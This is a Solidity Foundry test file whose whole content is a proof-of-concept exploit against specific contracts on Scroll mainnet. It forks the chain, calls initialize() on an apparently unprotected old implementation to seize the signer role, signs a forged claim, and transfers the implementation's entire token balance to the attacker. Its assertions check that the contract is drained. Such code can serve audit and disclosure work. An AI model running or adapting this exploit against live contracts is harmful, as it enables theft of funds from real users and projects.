// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Test.sol";
interface IERC20H { function balanceOf(address) external view returns(uint256); function transfer(address,uint256) external returns(bool); }
interface IOldH {
    struct UserAllocationData { address user; uint256 allocation; uint256 unlockAmount; uint256 expirationTime; bytes32 functionName; bytes32 activityName; bytes32 userDecision; address vaultAddress; }
    function initialize(address,address,address,address,address,uint256,uint256,uint256,uint256,address) external;
    function claim(UserAllocationData calldata data, bytes calldata signature, address signer) external;
}
contract Helper {
    address immutable public owner;
    constructor(){ owner=msg.sender; }
    function execute(address oldImpl,address dapp,uint256 allocation,bytes calldata sig) external {
        require(msg.sender==owner,"only owner");
        IOldH(oldImpl).initialize(owner,owner,owner,owner,owner,1,1000,4000000000,0,dapp);
        IOldH.UserAllocationData memory d=IOldH.UserAllocationData({
            user:address(this), allocation:allocation, unlockAmount:0, expirationTime:9999999999,
            functionName:0xB8b758361d5e84380eF1e632f89d8e76a8677dBc3f4b93a4f9d75d2a6048f312,
            activityName:0xF0Af2647fD5e2c40950F022Ae3Ee616BAC796dE5ea6f3316e4c13c4d65ff8c9f,
            userDecision:bytes32(0), vaultAddress:address(1)
        });
        IOldH(oldImpl).claim(d,sig,owner);
        IERC20H(dapp).transfer(owner,IERC20H(dapp).balanceOf(address(this)));
    }
}
contract HelperTest is Test {
    address constant OLD=0x5FC429110A64bC51b57Ca86dCE1714FD0fBec303;
    address constant DAPP=0xb0643F7b3e2E2F10FE4e38728a763eC05f4ADeC3;
    bytes32 constant TYPEHASH=0xc7E5Fb273A920CF503500E9cDCf43c86Fe6957d85fa0c26b01b1d87b301f3218;
    bytes32 constant HASHED_NAME=0x362EaFAA410e28a0715a09616eC7c67e89839052e284967715bdb2514e38c8b8;
    bytes32 constant HASHED_VERSION=0xc89efDAA54C0F20C7aDF612882df0950f5a951637e0307cdcb4c672f298b8bc6;
    function test_helper_atomic() public {
        vm.createSelectFork("https://scroll-rpc.publicnode.com", 37161384);
        uint256 pk=0x7f15C3B9A84E2d6F1B0C9e4a2D7f8B6c3a1E5D9f2b7c4a8e1d6f3b9c2a5e7d41;
        address me=vm.addr(pk);
        vm.startPrank(me);
        Helper h=new Helper();
        uint256 alloc=IERC20H(DAPP).balanceOf(OLD);
        bytes32 dom=keccak256(abi.encode(keccak256("EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)"),HASHED_NAME,HASHED_VERSION,block.chainid,OLD));
        bytes32 sh=keccak256(abi.encode(TYPEHASH,address(h),alloc,uint256(0),uint256(9999999999),
            0xB8b758361d5e84380eF1e632f89d8e76a8677dBc3f4b93a4f9d75d2a6048f312,
            0xF0Af2647fD5e2c40950F022Ae3Ee616BAC796dE5ea6f3316e4c13c4d65ff8c9f,
            bytes32(0),address(1)));
        bytes32 dig=keccak256(abi.encodePacked(hex"1901",dom,sh));
        (uint8 v,bytes32 r,bytes32 s)=vm.sign(pk,dig);
        h.execute(OLD,DAPP,alloc,abi.encodePacked(r,s,v));
        vm.stopPrank();
        require(IERC20H(DAPP).balanceOf(me)==alloc,"owner not paid");
        require(IERC20H(DAPP).balanceOf(OLD)==0,"impl not drained");
        emit log_named_uint("owner DAPP",IERC20H(DAPP).balanceOf(me));
    }
}
